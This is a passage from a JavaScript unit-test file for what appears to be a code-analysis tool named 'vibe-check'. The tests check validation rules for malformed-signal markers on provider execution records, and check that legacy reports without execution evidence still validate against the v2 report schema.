    'a marked observation cannot coexist with a persisted signal',
  );
  assert.throws(
    () => mk({ ...markedBase(), executionStatus: /** @type {'ok'} */ ('ok') }),
    /non-failing execution status/,
    'a marked observation cannot coexist with a successful execution status',
  );
  assert.throws(
    () =>
      mk({
        ...markedBase(),
        executionStatus: /** @type {'analyzer-failure'} */ ('analyzer-failure'),
        captureIntegrity: /** @type {'timeout'} */ ('timeout'),
        completeness: /** @type {'unknown'} */ ('unknown'),
      }),
    /successful capture/,
    'a marked observation requires a successful capture',
  );
  assert.throws(
    () => mk({ ...COMPLETE_ATTEMPT(), malformedSignalObserved: /** @type {any} */ ('yes') }),
    /must be a boolean when present/,
    'a non-boolean marker is rejected',
  );

  // the consistent marked record is accepted and preserved.
  const valid = mk(markedBase());
  assert.equal(valid.attempts[0].malformedSignalObserved, true);
  assert.equal(valid.attempts[0].signal, null);
});

test('P01: defense-in-depth — the marked record can never satisfy complete retrieval', () => {
  // Every other dimension of COMPLETE_ATTEMPT() satisfies the predicate; the
  // marker alone must block it (the constructor normally forbids this
  // combination — the guard is locally enforced defense-in-depth).
  const forged = { ...COMPLETE_ATTEMPT(), signal: null, malformedSignalObserved: true };
  assert.equal(completeRetrievalSatisfied(forged), false, 'the marked observation blocks complete retrieval even with otherwise-perfect evidence');
  const unmarked = { ...COMPLETE_ATTEMPT(), signal: null };
  assert.equal(completeRetrievalSatisfied(unmarked), true, 'control: the same record without the marker satisfies the predicate');
  const historicalAbsent = { ...COMPLETE_ATTEMPT(), signal: null };
  delete /** @type {any} */ (historicalAbsent).malformedSignalObserved;
  assert.equal(completeRetrievalSatisfied(historicalAbsent), true, 'historical absence is not a blocker — no evidence is manufactured');
});

test('Option B: historical reports without evidence read cleanly — nothing fabricated', async () => {
  const legacy = executionRecord('phpstan', 'completed-with-findings', { matches: 1 });
  assert.equal(legacy.executionEvidence, undefined, 'the property must be ABSENT, not defaulted');
  const normalized = normalizeExecution(legacy);
  assert.equal(normalized.executionEvidence, undefined, 'normalizeExecution must not fabricate evidence');
  const report = /** @type {import('../src/types.mjs').Report} */ (/** @type {unknown} */ ({
    schemaVersion: 2,
    engine: { name: 'vibe-check', version: '0.1.0', commit: 'test' },
    generatedAt: '2026-12-14T10:00:00Z',
    riskScore: { total: 0, max: 350, tier: 'green', riskPercentage: 0 },
    pillars: [],
    findings: [],
    dependencies: { total: 0, critical: 0, high: 0, medium: 0, low: 0 },
    skippedProviders: [],
    providerExecution: [normalized],
  }));
  const errors = validate(createValidator(), await loadSchema(REPORT_SCHEMA_V2_PATH), report);
  assert.equal(errors.length, 0, 'historical-shaped records must remain valid against the amended schema');
  const read = normalizeForConsumers(JSON.parse(JSON.stringify(report)), 2);
  assert.equal(read.providerExecution?.[0]?.executionEvidence, undefined, 'the reader never fabricates evidence');
});
